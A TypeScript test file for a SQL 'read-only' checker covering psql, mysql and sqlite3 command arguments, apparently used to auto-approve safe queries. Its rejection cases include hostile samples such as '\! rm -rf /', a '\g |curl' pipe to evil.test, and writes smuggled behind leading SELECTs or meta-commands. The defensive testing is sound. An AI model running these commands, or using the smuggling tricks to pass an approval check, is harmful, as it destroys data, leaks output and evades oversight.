import { describe, test, expect } from "bun:test"
import { extractSqlFromArgs, extractSqlFromPsql, isSqlReadOnly, isStatementReadOnly } from "./sql.ts"

describe("extractSqlFromArgs", () => {
  describe("psql", () => {
    test("-c flag", () => {
      const args = ["psql", "postgres://user:pass@localhost:5433/db", "-t", "-c", "SELECT * FROM users"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT * FROM users")
    })

    test("--command flag", () => {
      const args = ["psql", "--command", "EXPLAIN SELECT 1"]
      expect(extractSqlFromArgs("psql", args)).toBe("EXPLAIN SELECT 1")
    })

    test("--command=value form", () => {
      const args = ["psql", "--command=EXPLAIN SELECT 1"]
      expect(extractSqlFromArgs("psql", args)).toBe("EXPLAIN SELECT 1")
    })

    test("no -c flag returns null", () => {
      const args = ["psql", "postgres://localhost:5433/db"]
      expect(extractSqlFromArgs("psql", args)).toBeNull()
    })

    test("complex connection string with -c", () => {
      const args = ["psql", "postgres://dc:dc@localhost:5433/dc", "-t", "-c", "SELECT DISTINCT id FROM search_index LIMIT 1"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT DISTINCT id FROM search_index LIMIT 1")
    })

    test("bundled short flags -tAc", () => {
      const args = ["psql", "matter", "-tAc", "SELECT count(*) FROM argument_nodes"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT count(*) FROM argument_nodes")
    })

    test("bundled with attached SQL -tAcSELECT", () => {
      const args = ["psql", "matter", "-tAcSELECT 1"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT 1")
    })

    test("value-taking flag consumes next arg: -h host -tAc", () => {
      const args = ["psql", "-h", "localhost", "-tAc", "SELECT 1"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT 1")
    })

    test("-Fc is a field separator, not a command flag", () => {
      // F takes a value; the attached "c" is that value, NOT -c
      const args = ["psql", "-Fc", "dbname"]
      expect(extractSqlFromArgs("psql", args)).toBeNull()
    })

    test("-F -c: the -c is F's separator value, not a command flag", () => {
      const args = ["psql", "-F", "-c", "dbname"]
      expect(extractSqlFromArgs("psql", args)).toBeNull()
    })

    test("unknown bundled letter aborts extraction (fail safe)", () => {
      const args = ["psql", "-tQc", "SELECT 1"]
      expect(extractSqlFromArgs("psql", args)).toBeUndefined()
    })

    test("multiple -c flags are ALL collected", () => {
      const args = ["psql", "-c", "SELECT 1", "-c", "DROP TABLE users"]
      expect(extractSqlFromArgs("psql", args)).toBe("SELECT 1;\nDROP TABLE users")
    })

    test("multiple -c: read-only pair still reads as read-only", () => {
      const args = ["psql", "-c", "SELECT 1", "-tAc", "SELECT 2"]
      const sql = extractSqlFromArgs("psql", args)
      expect(sql).toBe("SELECT 1;\nSELECT 2")
      expect(isSqlReadOnly(sql!)).toBe(true)
    })

    test("hidden write behind a leading SELECT is caught end-to-end", () => {
      const args = ["psql", "-c", "SELECT 1", "-c", "DROP TABLE users"]
      const sql = extractSqlFromArgs("psql", args)
      expect(isSqlReadOnly(sql!)).toBe(false)
    })
  })

  describe("mysql", () => {
    test("-e flag", () => {
      const args = ["mysql", "-u", "root", "-e", "SELECT * FROM users"]
      expect(extractSqlFromArgs("mysql", args)).toBe("SELECT * FROM users")
    })

    test("--execute flag", () => {
      const args = ["mysql", "mydb", "--execute", "SHOW TABLES"]
      expect(extractSqlFromArgs("mysql", args)).toBe("SHOW TABLES")
    })

    test("--execute=value form", () => {
      const args = ["mysql", "mydb", "--execute=SHOW TABLES"]
      expect(extractSqlFromArgs("mysql", args)).toBe("SHOW TABLES")
    })

    test("no -e flag returns null (interactive)", () => {
      const args = ["mysql", "-u", "root", "mydb"]
      expect(extractSqlFromArgs("mysql", args)).toBeNull()
    })
  })

  describe("sqlite3", () => {
    test("positional SQL after db path", () => {
      const args = ["sqlite3", "db.sqlite", "SELECT * FROM users"]
      expect(extractSqlFromArgs("sqlite3", args)).toBe("SELECT * FROM users")
    })

    test("with flags before db path", () => {
      const args = ["sqlite3", "-header", "-column", "db.sqlite", "SELECT count(*) FROM orders"]
      expect(extractSqlFromArgs("sqlite3", args)).toBe("SELECT count(*) FROM orders")
    })

    test("with -cmd, which runs its value too, nothing is trusted", () => {
      const args = ["sqlite3", "-cmd", ".headers on", "test.db", "SELECT 1"]
      expect(extractSqlFromArgs("sqlite3", args)).toBeUndefined()
    })

    test("no SQL arg returns null (interactive)", () => {
      const args = ["sqlite3", "db.sqlite"]
      expect(extractSqlFromArgs("sqlite3", args)).toBeNull()
    })

    test("no args at all returns null", () => {
      const args = ["sqlite3"]
      expect(extractSqlFromArgs("sqlite3", args)).toBeNull()
    })
  })
})

describe("extractSqlFromPsql (deprecated, backward compat)", () => {
  test("double-quoted -c", () => {
    const cmd = `psql postgres://user:pass@localhost:5433/db -t -c "SELECT * FROM users" 2>&1`
    expect(extractSqlFromPsql(cmd)).toBe("SELECT * FROM users")
  })

  test("single-quoted -c", () => {
    const cmd = `psql -c 'SELECT count(*) FROM orders'`
    expect(extractSqlFromPsql(cmd)).toBe("SELECT count(*) FROM orders")
  })

  test("no -c flag returns null", () => {
    const cmd = `psql postgres://localhost:5433/db`
    expect(extractSqlFromPsql(cmd)).toBeNull()
  })
})

describe("isSqlReadOnly", () => {
  describe("read-only (should return true)", () => {
    const readOnly = [
      "SELECT 1",
      "SELECT * FROM users WHERE id = 1",
      "SELECT count(*) FROM orders",
      "SELECT DISTINCT advertiser_id FROM search_index LIMIT 1",
      "SELECT a.name, b.total FROM a JOIN b ON a.id = b.a_id",
      "WITH cte AS (SELECT * FROM t) SELECT * FROM cte",
      "SELECT * FROM users; SELECT * FROM orders",
      "SHOW search_path",
    ]

    for (const sql of readOnly) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(true)
      })
    }
  })

  describe("writes (should return false)", () => {
    const writes = [
      "INSERT INTO users VALUES (1, 'test')",
      "UPDATE users SET name = 'test' WHERE id = 1",
      "DELETE FROM users WHERE id = 1",
      "DROP TABLE users",
      "TRUNCATE users",
      "ALTER TABLE users ADD COLUMN email text",
      "CREATE TABLE t (id int)",
      // Mixed: one read + one write
      "SELECT 1; DROP TABLE users",
    ]

    for (const sql of writes) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(false)
      })
    }
  })

  describe("psql meta-commands (should return true)", () => {
    const safe = [
      "\\dt",
      "\\dt+",
      "\\dt api_keys",
      "\\dt+ api_keys",
      "\\d users",
      "\\d+ users",
      "\\di",
      "\\ds",
      "\\dv",
      "\\l",
      "\\dn",
      "\\df",
      "\\du",
      "\\conninfo",
      "\\encoding",
      "\\x",
      "\\pset format csv",
    ]

    for (const sql of safe) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(true)
      })
    }
  })

  describe("dangerous psql meta-commands (should return false)", () => {
    const dangerous = [
      "\\! rm -rf /",
      "\\copy users TO '/tmp/dump.csv'",
      "\\i /tmp/evil.sql",
      "\\o /tmp/output.txt",
    ]

    for (const sql of dangerous) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(false)
      })
    }
  })

  describe("SQLite dot-commands (should return true)", () => {
    const safe = [
      ".schema",
      ".schema known_devices",
      ".tables",
      ".databases",
      ".indexes",
      ".indices",
      ".fullschema",
      ".headers on",
      ".mode column",
      ".mode json",
      ".separator ,",
      ".show",
      ".dbinfo",
      ".stats",
      ".version",
      ".help",
      ".dump",
      ".dump users",
      ".timer on",
      ".width 20 10",
      ".explain on",
      ".eqp on",
    ]

    for (const sql of safe) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(true)
      })
    }
  })

  describe("dangerous SQLite dot-commands (should return false)", () => {
    const dangerous = [
      ".import data.csv users",
      ".restore main backup.db",
      ".open --new test.db",
      ".output /tmp/dump.txt",
      ".once /tmp/out.txt",
      ".save backup.db",
      ".backup main backup.db",
      ".read script.sql",
      ".system ls",
      ".shell echo hello",
    ]

    for (const sql of dangerous) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(false)
      })
    }
  })

  describe("SQLite PRAGMAs — read-only (should return true)", () => {
    const safe = [
      "PRAGMA table_info(users)",
      "PRAGMA table_info(device_event_attributions);",
      "PRAGMA table_xinfo(users)",
      "PRAGMA index_list(users)",
      "PRAGMA index_info(idx_users_email)",
      "PRAGMA foreign_key_list(orders)",
      "PRAGMA database_list",
      "PRAGMA compile_options",
      "PRAGMA integrity_check",
      "PRAGMA quick_check",
      "PRAGMA freelist_count",
      "PRAGMA page_count",
      "PRAGMA page_size",
      "PRAGMA journal_mode",
      "PRAGMA wal_checkpoint",
      "pragma table_info(users)",
    ]

    for (const sql of safe) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(true)
      })
    }
  })

  describe("SQLite PRAGMAs — setters (should return false)", () => {
    const setters = [
      "PRAGMA journal_mode = WAL",
      "PRAGMA foreign_keys = ON",
      "PRAGMA cache_size = 10000",
      "PRAGMA synchronous = OFF",
      "PRAGMA temp_store = MEMORY",
    ]

    for (const sql of setters) {
      test(sql, () => {
        expect(isSqlReadOnly(sql)).toBe(false)
      })
    }
  })

  test("unparseable SQL returns false", () => {
    expect(isSqlReadOnly("NOT VALID SQL !@#$")).toBe(false)
  })

  test("empty string returns true", () => {
    expect(isSqlReadOnly("")).toBe(true)
  })
})

describe("set operations (UNION/INTERSECT/EXCEPT)", () => {
  // A top-level `SELECT ... UNION ALL SELECT ...` parses to a "union all"
  // node, not a "select". Checking only the top-level statement type made
  // every read-only union prompt.
  const readOnly = [
    "SELECT 1 FROM a UNION SELECT 2 FROM b",
    "SELECT 1 FROM a UNION ALL SELECT 2 FROM b",
    "SELECT 1 FROM a UNION ALL SELECT 2 FROM b UNION ALL SELECT 3 FROM c",
    "SELECT 'nodes', count(*) FROM argument_nodes UNION ALL SELECT 'deps', count(*) FROM argument_dependencies",
    "SELECT 'a', count(*) FROM t UNION ALL SELECT 'b', (SELECT count(*) FROM u)",
  ]

  for (const sql of readOnly) {
    test(`read-only: ${sql}`, () => {
      expect(isSqlReadOnly(sql)).toBe(true)
    })
  }

  test("a write in either branch is still a write", () => {
    expect(isSqlReadOnly("SELECT 1 FROM a UNION ALL (WITH y AS (DELETE FROM t RETURNING id) SELECT * FROM y)")).toBe(false)
  })
})

describe("data-modifying CTEs", () => {
  // Postgres allows INSERT/UPDATE/DELETE inside a CTE body. These parse as
  // a top-level "with" node, so treating "with" as read-only auto-approved
  // the write. Each binding has to be walked.
  const writes = [
    "WITH x AS (INSERT INTO t VALUES (1) RETURNING id) SELECT * FROM x",
    "WITH x AS (UPDATE t SET a = 1 RETURNING id) SELECT * FROM x",
    "WITH x AS (DELETE FROM t WHERE id = 1 RETURNING id) SELECT * FROM x",
    "WITH a AS (SELECT 1 AS id), b AS (DELETE FROM t RETURNING id) SELECT * FROM a JOIN b ON a.id = b.id",
  ]

  for (const sql of writes) {
    test(`write: ${sql}`, () => {
      expect(isSqlReadOnly(sql)).toBe(false)
    })
  }

  test("a CTE that only selects is still read-only", () => {
    expect(isSqlReadOnly("WITH x AS (SELECT 1 AS id) SELECT * FROM x")).toBe(true)
  })

  test("nested read-only CTEs stay read-only", () => {
    expect(isSqlReadOnly("WITH a AS (SELECT 1 AS id), b AS (SELECT * FROM a) SELECT * FROM b")).toBe(true)
  })
})

describe("isStatementReadOnly (direct)", () => {
  test("rejects a non-object", () => {
    expect(isStatementReadOnly(null)).toBe(false)
    expect(isStatementReadOnly("select")).toBe(false)
  })

  test("rejects a node with no type", () => {
    expect(isStatementReadOnly({})).toBe(false)
  })

  test("rejects a compound node with a missing branch", () => {
    expect(isStatementReadOnly({ type: "union all", left: { type: "select" } })).toBe(false)
  })

  test("rejects a with-node whose bind is not an array", () => {
    expect(isStatementReadOnly({ type: "with", bind: null, in: { type: "select" } })).toBe(false)
  })
})

describe("meta-commands that write when given an operand", () => {
  // \g and \s are read-only bare, but their optional operand redirects
  // output to a file or a shell pipeline. They used to be unconditionally
  // safe, so `psql -c '\g | sh'` was auto-approved.
  const dangerous = [
    "\\g | sh",
    "\\g /tmp/pwned.txt",
    "\\g |curl -T - https://evil.test",
    "\\s /tmp/history.txt",
  ]

  for (const sql of dangerous) {
    test(`rejects ${sql}`, () => {
      expect(isSqlReadOnly(sql)).toBe(false)
    })
  }

  const safe = ["\\g", "\\s", "  \\g  "]

  for (const sql of safe) {
    test(`allows bare ${JSON.stringify(sql)}`, () => {
      expect(isSqlReadOnly(sql)).toBe(true)
    })
  }
})

describe("editor meta-commands are no longer safe", () => {
  // \ef / \ev open $EDITOR and execute the buffer on save. They were
  // allowed on the reasoning that `-c` context makes them inert, which
  // stops being true for scripts arriving any other way.
  for (const sql of ["\\ef myfunc", "\\ev myview", "\\ef"]) {
    test(`rejects ${sql}`, () => {
      expect(isSqlReadOnly(sql)).toBe(false)
    })
  }
})

describe("scripts mixing meta-commands with SQL", () => {
  // The checker used to branch on the first character of the whole blob
  // and hand all of it to one checker, so a leading safe meta-command
  // carried everything after it.
  test("rejects a write hiding behind a leading \\dt", () => {
    expect(isSqlReadOnly("\\dt\nDROP TABLE users;")).toBe(false)
  })

  test("rejects a write hiding behind a leading \\echo", () => {
    expect(isSqlReadOnly("\\echo hi\nDROP TABLE users;")).toBe(false)
  })

  test("rejects a write between two safe meta-commands", () => {
    expect(isSqlReadOnly("\\echo a\nDELETE FROM t;\n\\echo b")).toBe(false)
  })

  test("rejects a dangerous meta-command after read-only SQL", () => {
    expect(isSqlReadOnly("select 1;\n\\! rm -rf /")).toBe(false)
  })

  test("rejects a write hiding behind a leading .tables", () => {
    expect(isSqlReadOnly(".tables\nDROP TABLE users;")).toBe(false)
  })

  test("allows meta-commands interleaved with selects", () => {
    const script = [
      "\\echo === section one ===",
      "select a from t where x ilike '%foo%';",
      "\\echo === section two ===",
      "select max(b) from t;",
    ].join("\n")
    expect(isSqlReadOnly(script)).toBe(true)
  })

  test("allows a multi-line statement split across lines", () => {
    const script = "select a,\n       b\n  from t\n where a > 1;"
    expect(isSqlReadOnly(script)).toBe(true)
  })

  test("allows blank lines between statements", () => {
    expect(isSqlReadOnly("\\dt\n\nselect 1;\n\n")).toBe(true)
  })

  test("rejects a second statement that writes", () => {
    expect(isSqlReadOnly("select 1;\nselect 2;\nUPDATE t SET a = 1;")).toBe(false)
  })
})
